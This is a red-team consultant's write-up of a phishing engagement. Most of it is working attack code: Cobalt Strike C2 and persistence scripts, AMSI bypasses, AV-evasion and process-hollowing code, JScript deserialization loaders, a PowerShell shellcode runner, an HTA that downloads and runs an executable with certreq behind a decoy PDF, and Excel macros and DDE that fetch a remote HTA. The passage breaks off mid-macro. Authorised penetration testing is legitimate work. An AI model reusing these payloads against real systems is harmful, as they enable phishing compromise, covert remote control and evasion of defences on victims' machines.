# Documenting a recent social engineering engagement

Below are the technical details for a recent Social Engineering engagement. This documentation aims to provide a head start to future projects so that the consultant does not have to start from zero.

The following methodology is far from clean/optimum; the capabilities were developed under hard time constraints. However, as most engineering fields, ideas can be reused.

The names have been changed to protect \*some\* innocent.

- [Infrastructure](#Documentingarecentsocialengineeringengagement-Infrastructure)
  - [Teamserver](#Documentingarecentsocialengineeringengagement-Teamserver)
  - [Redirector](#Documentingarecentsocialengineeringengagement-Redirector)
- [Persistence](#Documentingarecentsocialengineeringengagement-Persistence)
- [Cobalt Strike malleable profile](#Documentingarecentsocialengineeringengagement-CobaltStrikemalleableprofile)
- [AMSI bypass](#Documentingarecentsocialengineeringengagement-AMSIbypass)
- [Typosquatting](#Documentingarecentsocialengineeringengagement-Typosquatting)
- [Gsuite Email filtering](#Documentingarecentsocialengineeringengagement-GsuiteEmailfiltering)
  - [Attaching payload inside email](#Documentingarecentsocialengineeringengagement-Attachingpayloadinsideemail)
  - [Embed link inside email](#Documentingarecentsocialengineeringengagement-Embedlinkinsideemail)
- [Payloads development](#Documentingarecentsocialengineeringengagement-Payloadsdevelopment)
  - [LOLBAS](#Documentingarecentsocialengineeringengagement-LOLBAS)
  - [Custom executable hosting CS payload](#Documentingarecentsocialengineeringengagement-CustomexecutablehostingCSpayload)
    - [Encryptor methodology](#Documentingarecentsocialengineeringengagement-Encryptormethodology)
    - [Malware - decryptor](#Documentingarecentsocialengineeringengagement-Malware-decryptor)
    - [Initial access Process Injection](#Documentingarecentsocialengineeringengagement-InitialaccessProcessInjection)
- [Logging](#Documentingarecentsocialengineeringengagement-Logging)
- [Weaponisation](#Documentingarecentsocialengineeringengagement-Weaponisation)
  - [GadgetToJScript](#Documentingarecentsocialengineeringengagement-GadgetToJScript)
    - [Process](#Documentingarecentsocialengineeringengagement-Process)
    - [Resulting code:](#Documentingarecentsocialengineeringengagement-Resultingcode:)
  - [Dotnet2JScript](#Documentingarecentsocialengineeringengagement-Dotnet2JScript)
    - [Process](#Documentingarecentsocialengineeringengagement-Process.1)
    - [Resulting code (manual obfuscation)](#Documentingarecentsocialengineeringengagement-Resultingcode(manualobfuscation))
  - [HTA - Drop and Execute](#Documentingarecentsocialengineeringengagement-HTA-DropandExecute)
  - [Obfuscate powershell - CS Resource Kit](#Documentingarecentsocialengineeringengagement-Obfuscatepowershell-CSResourceKit)
    - [Process](#Documentingarecentsocialengineeringengagement-Process.2)
    - [Manually obfuscated PowerShell Code (currently not flagged by AV)](#Documentingarecentsocialengineeringengagement-ManuallyobfuscatedPowerShellCode(currentlynotflaggedbyAV))
  - [certreq- dl and execute (our choice)](#Documentingarecentsocialengineeringengagement-certreq-dlandexecute(ourchoice))
  - [Custom HTA - (while 1) {get cmd - sleep - repeat}](#Documentingarecentsocialengineeringengagement-CustomHTA-(while1){getcmd-sleep-repeat})
  - [Office](#Documentingarecentsocialengineeringengagement-Office)
    - [Excel Macro - PowerShell edition](#Documentingarecentsocialengineeringengagement-ExcelMacro-PowerShelledition)
    - [DDE - COM - ExcelApplication](#Documentingarecentsocialengineeringengagement-DDE-COM-ExcelApplication)
    - [DDE - COM - Excel.ChartApplication (same as above)](#Documentingarecentsocialengineeringengagement-DDE-COM-Excel.ChartApplication(sameasabove))
    - [COM - IE download and Run](#Documentingarecentsocialengineeringengagement-COM-IEdownloadandRun)
    - [XLM4 (Download file)](#Documentingarecentsocialengineeringengagement-XLM4(Downloadfile))
    - [XLM4 (Execute .HTA)](#Documentingarecentsocialengineeringengagement-XLM4(Execute.HTA))
- [CI/CD](#Documentingarecentsocialengineeringengagement-CI/CD)
  - [Code](#Documentingarecentsocialengineeringengagement-Code)
- [Lessons learned](#Documentingarecentsocialengineeringengagement-Lessonslearned)

# Infrastructure

2 LightSail servers used. You definitely need more than 2. but. time. constraints.

## Teamserver

tmux:

```
# Window 1 serving teamserver
sudo ./teamserver 35.111.132.222 ds123ud092332d2D231d23d323ddwqdjhuih /home/malleable.profile

# Window 2 to accomplish persistence
./agscript localhost 50050 stintixis ds123ud092332d2D231d23d323ddwqdjhuih /home/ubuntu/cobaltstrike/uploads/persist.cna
```

## Redirector

Modapache should be preferred under normal constraints.

```
# Dump redirector
sudo socat TCP4-LISTEN:443,fork TCP4:35.111.132.222:443
```

Port 80 is serving all payloads (.hta, .lnk, .zip, .exe, .js), which allows us to change the campaigns and pretexts ad hoc. Service them over port 80 is a foul; Port 443 with a valid certificate should be used.

More importantly, for HTTP, Gsuite requires "Right click" -> Save as, in order to open a link, which is inappropriate for Social Engineering. However, for HTTPs, the link will open with a simple click.

# Persistence

The UserInitMprLogonScript technique was utilised due to its lower scrutiny by EDRs. `reg add "HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run" /v iexplorer /t REG_SZ /d "c:\users\public\Documents\hollow.exe`

Microsoft Office Trusted Locations can be considered for host persistence as they allow DLL or Macros to execute despite the configured security settings (Ignores if macros or Add-ins have been blocked by GPO).

Another option would be scheduled tasks as follows: `schtasks /create /sc minute /mo 5 /tn blah /tr calc.exe`

The following aggressor script exhibits the commands to be executed upon beacon connection

```
on beacon_initial {

    # Establish persistence
    btimestomp($1, "c:\\users\\public\\Documents\\hollow.exe", 'c:\windows\system32\calc.exe');
    bshell($1,'reg add "HKEY_CURRENT_USER\Environment" /v "UserInitMprLogonScript" /t REG_SZ /d "c:\\users\\public\\Documents\\hollow.exe" /f');
    # bshell($1,'reg add "HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run" /v iexplorer /t REG_SZ /d "c:\users\public\Documents\hollow.exe"');

    # Initial recon
    binput($1,"ps");
    bps($1);

    binput($1, "net user");
    bshell($1, "net user");

    binput($1, "net localgroup administrators");
    bshell($1, "net localgroup administrators");

    binput($1, "ipconfig /all");
    bshell($1, "ipconfig /all");

    binput($1, "whoami /groups");
    bshell($1, "whoami /groups");

    binput($1, "screenshot");
    bscreenshot($1);
}
```

After project ending, we want to remove our persistence in a clean/automated manner. Sample aggressor script below.

```
popup beacon_bottom {
    item "Clear persistence" {
        bshell($1,'reg delete "HKEY_CURRENT_USER\Environment" /v "UserInitMprLogonScript" /f');
        bshell($1,'reg delete "HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run" /v iexplorer /f');
        bshell($1,'del c:\users\public\Documents\hollow.exe');
    }
}
```

# Cobalt Strike malleable profile

A slightly custom Cobalt Strike malleable profile was developed for the purpose of the engagement.

```
set sleeptime "4213";
set jitter "37";
set tcp_port "6976";
set useragent "Mozilla/5.0 (Linux; Android 6.0; HTC One X10 Build/MRA58K; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0";

dns-beacon {
# set dns_idle "88.187.235.94";
#set dns_stager_subhost "ns1.";
set maxdns "250";
set dns_sleep "104";
set dns_ttl "3600";
set dns_max_txt "252";
#set beacon "remote.";
#set get_A "peg.";
#set get_AAAA "read.";
#set get_TXT "vase.";
#set put_metadata "remote.";
#set put_output "small.";
#set ns_response "zero";
}

set pipename "nihahas_##";
set pipename_stager "dhehece_##";

https-certificate {
        set CN "www.hidden.com.au";
        set O "hidden client";
        set L "Sydney";
        set ST "NSW";
        set C "AU";
        set validity "365";
}

http-config {
        header "Server" "Apache";
}

http-get "default" {

        set uri "/profile /tab_shop /favicon";

        client {

                header "Host" "www.hidden.com.au";
                header "Connection" "close";
                header "Accept-Language" "en-GB;q=0.9, *;q=0.7";

                metadata {
                        netbios;
                        base64;
                        prepend "wordpress_d6c0405e0d7ab18fd4e6a0b74fce40b0=";
                        header "Cookie";
                }

                parameter "flash" "true";

        }
        server {

                header "Connection" "close";
                header "Content-Type" "text/html";
                header "Server" "cloudflare";

                output {
                        netbiosu;
                        base64;
                        prepend "<!DOCTYPE html><!--[if IE 7]><html class='ie ie7' lang='en-US'><![endif]--><!--[if IE 8]><html class='ie ie8' lang='en-US'><![endif]--><!--[if !(IE 7) | !(IE 8)  ]><!--><html lang='en-US'><!--<![endif]-->    <head>        <meta charset='UTF-8' />        <meta name='viewport' content='width=device-width' />        <title>            Official Website        </title>        <meta name='description' content='Official Website' />        <meta name='keywords' content='Entertainment' />                    <meta property='og:title' content='' />            <meta property='og:url' content='https://www.";
                        print;
                }

        }

}

http-post "default" {

        set uri "/rs /mg /links";

        client {

                header "Host" "www.hidden.com.au";
                header "Connection" "close";
                header "Content-Type" "application/x-www-form-urlencoded";

                output {
                        netbiosu;
                        base64;
                        prepend "profiler=";
                        print;
                }

                id {
                        base64;
                        prepend "__session__id=";
                        header "Cookie";
                }

        }
        server {

                header "Status" "200";
                header "Connection" "close";
                header "Server" "Apache";

                output {
                        base64;
                        print;
                }

        }

}
http-stager "default" {

        set uri_x86 "/static-directory/posting.jpg";
        set uri_x64 "/wp-includes/massaction.jpg";

        client {

                header "Host" "www.hidden.com.au";
                header "Connection" "close";
                header "Accept-Encoding" "gzip";
                header "Accept-Language" "fr-CH, fr;q=0.9, en;q=0.8, de;q=0.7, *;q=0.5";

        }
        server {

                header "Content-Type" "image/jpeg";
                header "Server" "nginx";
                header "Connection" "close";

                output {
                        print;
                }

        }

}

stage {

        # set checksum "2";
        set userwx "false";
        set image_size_x86 "571090";
        set image_size_x64 "534875";
        set sleep_mask "true";
        set cleanup "true";
        set stomppe "true";
        set obfuscate "true";
        set compile_time "27 Feb 2021 11:18:36";
        set entry_point "82143";
        set name "debgly.dll";

        transform-x86 {
                prepend "\x90\x90\x90\x90\x90\x90\x90\x90";
                strrep "ReflectiveLoader" "Debely";
        }

        transform-x64 {
                prepend "\x90\x90\x90\x90\x90\x90\x90\x90";
                strrep "ReflectiveLoader" "Debely";
        }

}

process-inject {

        set allocator "NtMapViewOfSection";
        set min_alloc "15798";
        set userwx "false";
        set startrwx "false";

        transform-x86 {
                prepend "\x90\x90\x90";
        }
        transform-x64 {
                prepend "\x90\x90\x90";
        }

        execute {
                NtQueueApcThread;
                NtQueueApcThread-s;
                SetThreadContext;
                CreateThread;
                RtlCreateUserThread;
                CreateRemoteThread;
        }

}

post-ex {
        set spawnto_x86 "%windir%\\syswow64\\WUAUCLT.exe";
        set spawnto_x64 "%windir%\\sysnative\\WUAUCLT.exe";
        set obfuscate "true";
        set smartinject "true";
        set amsi_disable "true";
}
```

# AMSI bypass

A slightly custom AMSI bypass was developed for the purpose of the engagement.

```
[System.Runtime.InteropServices.Marshal]::Copy(0, 0, ((([ref].Assembly.GetTypes() | where {$_.Name -like "*amsiuti*"}).GetFields('NonPublic,Static') | ?{$_.name -like "*context"}).GetValue($null)), 1)
```

# Typosquatting

As per common Red Teaming practices, a very similar domain was obtained through typosquatting.

This led to a wealth of emails to our mispelled domain and gave the consultants straightforward pretexts to utilise for weaponisation delivery.

# Gsuite Email filtering

Client utilises G-suite (now known as Google Workspaces), which blocked out initial attempts of email delivery. The consultants approached this methodically to understand Gsuite behavior/patterns and deduce valid scenarios that would lead to a successful phishing campaign.

The following tables exhibit our methodology and current understanding of Gsuite email filtering, as of July 2021.

## Attaching payload inside email

|  |  |  |
| --- | --- | --- |
| **Delivery** | **Blocked by Gsuite?** | **Comments** |
| Executable | Fail | <https://support.google.com/mail/answer/6590?p=BlockedMessage&visit_id=637610102934865432-1901244574&rd=1#zippy=%2Cmessages-that-have-attachments> |
| No attachment | Pass |  |
| hta | Fail |  |
| lnk | Fail |  |
| zip | Fail | Google extracts contents. Same rules apply |
| rar | Fail |  |

Conclusion: Most attachments seem to get blocked

## Embed link inside email

|  |  |  |  |
| --- | --- | --- | --- |
| **Link contents** | **Analysis** | **Link inside email body** | **Blocked by Gsuite?** |
| Excel | No macro (old, reputable, trusted domain) | <https://www.ema.europa.eu/documents/template-form/template-be-used-notify-european-medcines-agency-concerned-member-states-withdrawn-products_en.xls> | Pass |
| No macro (new, untrusted domain) | <http://www.hiddendomain.com.au/nomacro.xls> | Pass |
| Includes msgbox macro | <http://www.hiddendomain.com.au/makro.xls> | Pass |
| AMSI bypass + Weapon | <http://www.hiddendomain.com.au/cmder.xls> | Pass |
| XLM4 -> downloads link | <http://www.hiddendomain.com.au/XLM4-download-cert.zip.xls> | Pass |
| Download and run HTA | <http://www.hiddendomain.com.au/COM-hidden-IE-download-run.xls> | Pass |
| Download and run HTA (over HTTPs) | <https://www.hiddendomain.com.au/COM-hidden-IE-download-run.xls> | Pass |
| HTA | .HTA link | [http://www.hiddendomain.com.au/cert.hta](http://www.snowhydro.com.au/cert.hta) | Pass |
| LNK | .LNK link | [http://www.hiddendomain.com.au/cert.](http://www.snowhydro.com.au/cert.hta)lnk | Pass |
| ZIP | .ZIP link | [http://www.hiddendomain.com.au/cert.](http://www.snowhydro.com.au/cert.hta)zip | Pass |

Conclusion: Links do not get blocked.

# Payloads development

## LOLBAS

Most LOLBINs are currently flagged by AV and potentially unusable for initial access, unless bypassed. For example, a VBA macro may be able bypass AMSI and subsequently use a flagged LOLBIN in an Excel. The objective was to download and execute custom code; `CertReq.exe` was chosen.

The following table shows if a lolbin is flagged by an AV or not, as of July 2021. Webdav servers were not explored to decrease our detection chances. This is not an all-inclusive list, just the things we tested for the purpose of the engagement.

- at.exe - Not working in windows 10
- Atbroker.exe - Flagged
- Bitsadmin.exe - Flagged
- Certutil.exe - Flagged
- CertReq.exe - Works
- Cmstp.exe - Flagged
- Dllhost.exe - Flagged
- ftp.exe - Works
- hh.exe - Not working
- ieexec.exe - Works
- MpCmdRun.exe - Flagged
- mmc.exe - Works
- Regsvr32.exe - Flagged

## Custom executable hosting CS payload

### Encryptor methodology

Generate payload from Cobaltstrike. Use XOR, Caesar and AES.

```
for (int i = 0; i < buf.Length; i++)
{
	encoded[i] = (byte)(((uint)buf[i] + 2) & 0xFF);     // caesar cipher
	encoded[i] = (byte)((uint)encoded[i] ^ 0xc3);       // simple xor
}
			
StringBuilder hex = new StringBuilder(encoded.Length * 2);
foreach (byte b in encoded)
{
	hex.AppendFormat("0x{0:x2}, ", b);
}
Console.WriteLine();
Console.WriteLine(" byte[] buf = new byte[] { " + hex.ToString() + "};");
Console.WriteLine();
```

### Malware - decryptor

Reverse the encryptor to avoid static analysis

Add custom bypasses for dynamic analysis:

- Sleep
- Check if sleep timing is actually accurate
- Sandboxes can't run all APIs. Execute 2-3 obscure APIs and check result: FlsAlloc(), VirtualAllocExNuma() and more

### Initial access Process Injection

The traditional VirtualAllocex, WriteProcessMemory, CreateRemoteThread technique (and all the similar deviations) has been beated to death and is detected by many AVs. We utilised Process Hollowing for our process injection purposes.

Limited code is shown below; it's intended to be incomplete so you can roll your own implementation. It's the methodology that counts:

```
bool res = CreateProcess(null, "C:\\Program Files\\Internet Explorer\\iexplore.exe", IntPtr.Zero, IntPtr.Zero, false, 0x4, IntPtr.Zero, null, ref si, out pi);

ZwQueryInformationProcess(hProcess, 0, ref bi, (uint)(IntPtr.Size * 6), ref tmp);
IntPtr ptrToImageBase = (IntPtr)((Int64)bi.PebBaseAddress + 0x10);

uint e_lfanew_offset = BitConverter.ToUInt32(data, 0x3C);
uint opthdr = e_lfanew_offset + 0x28;
uint entrypoint_rva = BitConverter.ToUInt32(data, (int)opthdr);
IntPtr addressOfEntryPoint = (IntPtr)(entrypoint_rva + (UInt64)svchostBase);

### Decrypt malware here ###

WriteProcessMemory(hProcess, addressOfEntryPoint, buf, buf.Length, out nRead);
ResumeThread(pi.hThread);

```

During, process creation, Block DLLs to avoid userland hooking from EDRs.

# Logging

There are many moving parts that need to be implemented and coordinated. This also means that many parts of the chain can go wrong. Indicative questions:

- Did the user click the link?
- Did the email land?
- Was our email attachment blocked? Was our email link blocked?
- Was our initial external link blocked by network filtering?
- Was our payload blocked by network filtering?

Bottom line, you need logging capabilities to debug (e.g. Apache logs, EC2 logs, TeamServer logs etc.) from day 1.

# Weaponisation

Both Gadget2JScript and Dotnet2JScript are flagged by AV.

These should work with an AMSI bypass.

## GadgetToJScript

### Process

```
.\GadgetToJScript.exe -i .\..\..\..\TestPayload\TestClass.cs -r System.Core.dll -w vbs -o c:\users\someone\Desktop\vbs1
```

### Resulting code:

```
function Base64ToStream(b,l) {
    var enc = new ActiveXObject("System.Text.ASCIIEncoding");
    var length = enc.GetByteCount_2(b);
    var ba = enc.GetBytes_4(b);
    var transform = new ActiveXObject("System.Security.Cryptography.FromBase64Transform");
    ba = transform.TransformFinalBlock(ba, 0, length);
    var ms = new ActiveXObject("System.IO.MemoryStream");
    ms.Write(ba, 0, l);
    ms.Position = 0;
    return ms;
}

var stage_1 = "AAEAAAD//9SZXNvdXJjZURpY3Rpb25hcnk+Cw==";
var stage_2 = "AAEAAAD/////AQAAAAAAAAAMAgAAAFdTeXN0ZW0uV2luZG93cy5Gb3JtcywgVmVyc2lvbj00LjAuMC4wLCBDdWx0dXJlPW5ldXRyYWwsIFlN5c3RlbS5Db2xsZWN0aW9ucy5JRW51bWVyYXRvcgZrAAAACE1vdmVOZXh0CgFJAAAAQwAAAAlrAAAACT4AAAAJagAAAAZuAAAAEkJvb2xlYW4gTW92ZU5leHQoKQZvAAAAGVN5c3RlbS5Cb29sZWFuIE1vdmVOZXh0KCkIAAAACgFKAAAAQgAAAAZwAAAAvQJTeXN0ZW0uRnVuY2AyW1tTeXN0ZW0uQ29sbGVjdGlvbnMuR2VuZXJpYy5JRW51bWVyYXRvcmAxW1tTeXN0ZW0uVHlwZSwgbXNjb3JsaWIsIFZlcnNpb249NC4wLjAuMCwgQ3VsdHVyZT1uZXV0cmFsLCBQdWJsaWNLZXlUb2tlbj1iNzdhNWM1NjE5MzRlMDg5XV0sIG1zY29ybGliLCBWZXJzaW9uPTQuMC4wLjAsIEN1bHR1cmU9bmV1dHJhbCwgUHVibGljS2V5VG9rZW49Yjc3YTVjNTYxOTM0ZTA4OV0sW1N5c3RlbS5UeXBlLCBtc2NvcmxpYiwgVmVyc2lvbj00LjAuMC4wLCBDdWx0dXJlPW5ldXRyYWwsIFB1YmxpY0tleVRva2VuPWI3N2E1YzU2MTkzNGUwODldXQk+AAAACgk+AAAABnIAAACEAVN5c3RlbS5Db2xsZWN0aW9ucy5HZW5lcmljLklFbnVtZXJhdG9yYDFbW1N5c3RlbS5UeXBlLCBtc2NvcmxpYiwgVmVyc2lvbj00LjAuMC4wLCBDdWx0dXJlPW5ldXRyYWwsIFB1YmxpY0tleVRva2VuPWI3N2E1YzU2MTkzNGUwODldXQZzAAAAC2dldF9DdXJyZW50CgFLAAAAQwAAAAlzAAAACT4AAAAJcgAAAAZ2AAAAGVN5c3RlbS5UeXBlIGdldF9DdXJyZW50KCkGdwAAABlTeXN0ZW0uVHlwZSBnZXRfQ3VycmVudCgpCAAAAAoBTAAAAEIAAAAGeAAAAMYBU3lzdGVtLkZ1bmNgMltbU3lzdGVtLlR5cGUsIG1zY29ybGliLCBWZXJzaW9uPTQuMC4wLjAsIEN1bHR1cmU9bmV1dHJhbCwgUHVibGljS2V5VG9rZW49Yjc3YTVjNTYxOTM0ZTA4OV0sW1N5c3RlbS5PYmplY3QsIG1zY29ybGliLCBWZXJzaW9uPTQuMC4wLjAsIEN1bHR1cmU9bmV1dHJhbCwgUHVibGljS2V5VG9rZW49Yjc3YTVjNTYxOTM0ZTA4OV1dCT4AAAAKCT4AAAAGegAAABBTeXN0ZW0uQWN0aXZhdG9yBnsAAAAOQ3JlYXRlSW5zdGFuY2UKAU0AAABDAAAACXsAAAAJPgAAAAl6AAAABn4AAAApU3lzdGVtLk9iamVjdCBDcmVhdGVJbnN0YW5jZShTeXN0ZW0uVHlwZSkGfwAAAClTeXN0ZW0uT2JqZWN0IENyZWF0ZUluc3RhbmNlKFN5c3RlbS5UeXBlKQgAAAAKAU4AAAAPAAAABoAAAAAmU3lzdGVtLkNvbXBvbmVudE1vZGVsLkRlc2lnbi5Db21tYW5kSUQEAAAACToAAAAQTwAAAAIAAAAJggAAAAgIACAAAASCAAAAC1N5c3RlbS5HdWlkCwAAAAJfYQJfYgJfYwJfZAJfZQJfZgJfZwJfaAJfaQJfagJfawAAAAAAAAAAAAAACAcHAgICAgICAgITE9J07irREYv7AKDJDyb3Cws=";

try {

    var shell = new ActiveXObject('WScript.Shell');
    ver = 'v4.0.30319';

    try {
        shell.RegRead('HKLM\\SOFTWARE\\Microsoft\\.NETFramework\\v4.0.30319\\');
    } catch(e) { 
        ver = 'v2.0.50727';
    }

    shell.Environment('Process')('COMPLUS_Version') = ver;

    var ms_1 = Base64ToStream(stage_1, 2341);
    var fmt_1 = new ActiveXObject('System.Runtime.Serialization.Formatters.Binary.BinaryFormatter');
    fmt_1.Deserialize_2(ms_1);
    
} catch (e) {
    try{        
        var ms_2 = Base64ToStream(stage_2, 14984);
        var fmt_2 = new ActiveXObject('System.Runtime.Serialization.Formatters.Binary.BinaryFormatter');
        fmt_2.Deserialize_2(ms_2);

    }catch (e2){}
}

```

## Dotnet2JScript

### Process

```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe /platform:x64 /target:library themalwarecode.cs
.\DotNetToJScript.exe -o Inject.js -v v4 Inject.dll
```

### Resulting code (manual obfuscation)

```
function sezvsino() {
new ActiveXObject('WScript.Shell').Environment('Process')('COMPLUS_Version') = 'v4.0.30319';
}
function debug(s) {}
function bas4ToLOL(bbb) {
    var eeeennnncccc = new ActiveXObject("System.Text.ASCIIEncoding");
    var mylen = eeeennnncccc.GetByteCount_2(bbb);
    var babababa = eeeennnncccc.GetBytes_4(bbb);
    var trs = new ActiveXObject("System.Security.Cryptography.FromBase64Transform");
    babababa = trs.TransformFinalBlock(babababa, 0, mylen);
    var mamamama = new ActiveXObject("System.IO.MemoryStream");
    mamamama.Write(babababa, 0, (mylen / 4) * 3);
    mamamama.Position = 0;
    return mamamama;
}

var seialzdojb = "AAEAAAD/////AQAAAAAAAAAEAQAAACJTAAKCwAAAQAAAAAAAAAEAQAAACJTAAKCwAAAQAAAAAAAAAEAQAAACJTAAKCwAAAQAAAAAAAAAEAQAAACJTAAKCwAAAQAAAAAAAAAEAQAAACJTAAKCwAAAQAAAAAAAAAEAQAAACJTAAKCwAAAQAAAAAAAAAEAQAAACJTAAKCwAAAQAAAAAAAAAEAQAAACJTAAKCwAAAQAAAAAAAAAEAQAAACJTAAKCwAAAQAAAAAAAAAEAQAAACJTAAKCwAAAQAAAAAAAAAEAQAAACJTAAKCwAAAQAAAAAAAAAEAQAAACJTAAKCwAAAQAAAAAAAAAEAQAAACJTAAKCwAA";
var wheredoigo = 'TestClass';

try {
    sezvsino();
    var hahahaha = bas4ToLOL(seialzdojb);
    var alalalal = new ActiveXObject('System.Collections.ArrayList');
    var f1m2t = new ActiveXObject('System.Runtime.Serialization.Formatters.Binary.BinaryFormatter');
    var aaaaaaaaa = f1m2t.Deserialize_2(hahahaha);
    alalalal.Add(undefined);
    var laststand = alalalal.ToArray();
    var ahem = aaaaaaaaa.DynamicInvoke(laststand);
    //var bbbbbbbbb = aaaaaaaaa.DynamicInvoke(alalalal.ToArray()).CreateInstance(wheredoigo);
    
} catch (e) {
    
}
```

## HTA - Drop and Execute

\*will be expanded soon\*

## Obfuscate powershell - CS Resource Kit

Download Resource Kit from CS website.

You can alter the skeleton templates until they are not flagged by the AV.

### Process

- Open PowerShell ISE.
- Paste the contents of 'template.x64.ps1' in ISE and execute.
- If flagged by AMSI, you need to locate the offending pattern.
- `Set-Clipboard -Value` is your friend.

Now, when you generate PowerShell payload in CobaltStrike, it won't be flagged by STATIC ANALYSIS.

Dynamic analysis will still catch you but the initial payload will run and you will get a shell.

If you deploy persistence, this might be adequate for your engagement

### Manually obfuscated PowerShell Code (currently not flagged by AV)

Set-StrictMode -Version 2

function func\_get\_proc\_address { Param ($var\_module, $var\_procedure) $var\_unsafe\_native\_methods = ([AppDomain]::CurrentDomain.GetAssemblies() | Where-Object { $*.GlobalAssemblyCache -And $*.Location.Split('\')[-1].Equals('System.dll') }).GetType('Microsoft.Win32.UnsafeNativeMethods') $var\_gpa = $var\_unsafe\_native\_methods.GetMethod('GetProcAddress', [Type[]] @('System.Runtime.InteropServices.HandleRef', 'string')) return $var\_gpa.Invoke($null, @([System.Runtime.InteropServices.HandleRef](New-Object System.Runtime.InteropServices.HandleRef((New-Object IntPtr), ($var\_unsafe\_native\_methods.GetMethod('GetModuleHandle')).Invoke($null, @($var\_module)))), $var\_procedure)) }

function func\_get\_delegate\_type { Param ( [Parameter(Position = 0, Mandatory = $True)] [Type[]] $var\_parameters, [Parameter(Position = 1)] [Type] $var\_return\_type = [Void] )

```
$var_type_builder = [AppDomain]::CurrentDomain.DefineDynamicAssembly((New-Object System.Reflection.AssemblyName('ReflectedDelegate')), [System.Reflection.Emit.AssemblyBuilderAccess]::Run).DefineDynamicModule('InMemoryModule', $false).DefineType('MyDelegateType', 'Class, Public, Sealed, AnsiClass, AutoClass', [System.MulticastDelegate])
$var_type_builder.DefineConstructor('RTSpecialName, HideBySig, Public', [System.Reflection.CallingConventions]::Standard, $var_parameters).SetImplementationFlags('Runtime, Managed')
$var_type_builder.DefineMethod('Invoke', 'Public, HideBySig, NewSlot, Virtual', $var_return_type, $var_parameters).SetImplementationFlags('Runtime, Managed')

return $var_type_builder.CreateType()
```

}

```
If ([IntPtr]::size -eq 8) {
	
	invoke-command -scriptblock {$a = [Ref].Assembly.GetType('System.Management.Automation.Ams'+'iUtils');$b = $a.GetField('a'+'m'+'siIn'+'itFa'+'iled','NonPublic,Static');$b.SetValue($null,$true);}

	[Byte[]]$var_code = [System.Convert]::FromBase64String('%%DATA%%')

	for ($omega = 0; $omega -lt $var_code.Count; $omega++) {
		$var_code[$omega] = $var_code[$omega] -bxor 35
	}

	$var_va = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer((func_get_proc_address kernel32.dll VirtualAlloc), (func_get_delegate_type @([IntPtr], [UInt32], [UInt32], [UInt32]) ([IntPtr])))
	$var_buffer = $var_va.Invoke([IntPtr]::Zero, $var_code.Length, 0x3000, 0x40)
	[System.Runtime.InteropServices.Marshal]::Copy($var_code, 0, $var_buffer, $var_code.length)

	$var_runme = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer($var_buffer, (func_get_delegate_type @([IntPtr]) ([Void])))
	$var_runme.Invoke([IntPtr]::Zero)
}  

```

## certreq- dl and execute (our choice)

### payload.hta

```
<html>
<head>
<script language="JScript">

var CIMv2 = GetObject("winmgmts:{impersonationLevel=impersonate}!\\\\.\\root\\CIMv2")
  
# Hard to implement sleep in javascript. this is a good way.
function sleep(count) {
    var event_gen = CIMv2.ExecNotificationQuery("SELECT * FROM __InstanceModificationEvent WHERE TargetInstance ISA \"Win32_LocalTime\"")
    for(var i = 0; i < count; i++) {
        event_gen.NextEvent();
    }
}

function runnner(cmd)
    {
        var r = new ActiveXObject("WScript.Shell").Run(cmd);
    }

# Open a page so that the victim sees something "legit"
runnner('cmd /c start https://www.hidden.com.au/wp-content/uploads/2020/04/POL-002-Health-and-Safety-Policy.pdf');

# certreq.exe complains if the file already exists. Need to delete first.
runnner('cmd /c del c:\\users\\public\\Documents\\hollow.exe');
sleep(1);

# Download locally
runnner('cmd /c start /min C:\\Windows\\System32\\certreq.exe -Post -config http://www.hidden.com.au/hollow.exe c:\\windows\\win.ini c:\\users\\public\\Documents\\hollow.exe');
sleep(4);

# Run
runnner('cmd /c start /min c:\\users\\public\\Documents\\hollow.exe');

</script>
</head>
<body>
<script language="JScript">
self.close();
</script>
</body>
</html>
```

## Custom HTA - (while 1) {get cmd - sleep - repeat}

The following code is a simple skeleton.

You need to add sleep function (if you paid attention, you will find relevant snippet code in this document ``` CIMv2.ExecNotificationQuery`) ``

`---`

```
<html>
<head>
<script language="JScript">

setTimeout(function () {
        /  
    }, 10000);

var url = "http://www.hidden.com.au/cmd";
var Object = WScript.CreateObject('MSXML2.XMLHTTP');

while true
{
	Object.Open('GET', url, false);
	Object.Send();
	var command = Object.ResponseBody;
	var r = new ActiveXObject("WScript.Shell").Run(cmd);
}

</script>
</head>
<body>
<script language="JScript">
self.close();
</script>
</body>
</html>
```

## Office

There are too many COM objects that can be abused to achieve execution. Some examples below.

### Excel Macro - PowerShell edition

```
Private Sub Workbook_Open()
    sh
    mpe
End Sub


Sub mpe()
    PS_GetOutput ("[System.Runtime.InteropServices.Marshal]::Copy(0, 0, ((([ref].Assembly.GetTypes() | where {$_.Name -like '*amsiuti*'}).GetFields('NonPublic,Static') | ?{$_.name -like '*context'}).GetValue($null)), 1)")
    PS_GetOutput ("c:\windows\system32\mshta.exe http://www.hidden.com.au/cert.hta")
End Sub


` Change sheets so that victim doesn't suspect the attack
Sub sh()
    If ActiveWorkbook.Worksheets(1).Visible Then
        Dim mehcount As Integer
        Dim I As Integer
        mehcount = ActiveWorkbook.Worksheets.Count
        For I = 1 To mehcount
            ActiveWorkbook.Worksheets(I).Visible = True
        Next I
        ActiveWorkbook.Worksheets(1).Visible = False
        ActiveWorkbook.Worksheets(2).Activate
    End If
End Sub

Public Function PS_GetOutput(ByVal sPSCmd As String) As String
    'Setup the powershell command properly
    sPSCmd = "powershell -command " & sPSCmd
    'Execute and capture the returned value
    PS_GetOutput = CreateObject("WScript.Shell").Exec(sPSCmd).StdOut.ReadAll
End Function
```

### DDE - COM - ExcelApplication

```
Private Sub Workbook_Open()
    sh
    mpe
End Sub


Sub mpe()
    Set obj = CreateObject("Excel.Application")
    obj.DisplayAlerts = False
    obj.DDEInitiate "cmd", "/c c:\Windows\System32\mshta.exe http://www.hidden.com.au/cert.hta"
End Sub


Sub sh()
    If ActiveWorkbook.Worksheets(1).Visible Then
        Dim mehcount As Integer
        Dim I As Integer
        mehcount = ActiveWorkbook.Worksheets.Count
        For I = 1 To mehcount
            ActiveWorkbook.Worksheets(I).Visible = True
        Next I
        ActiveWorkbook.Worksheets(1).Visible = False
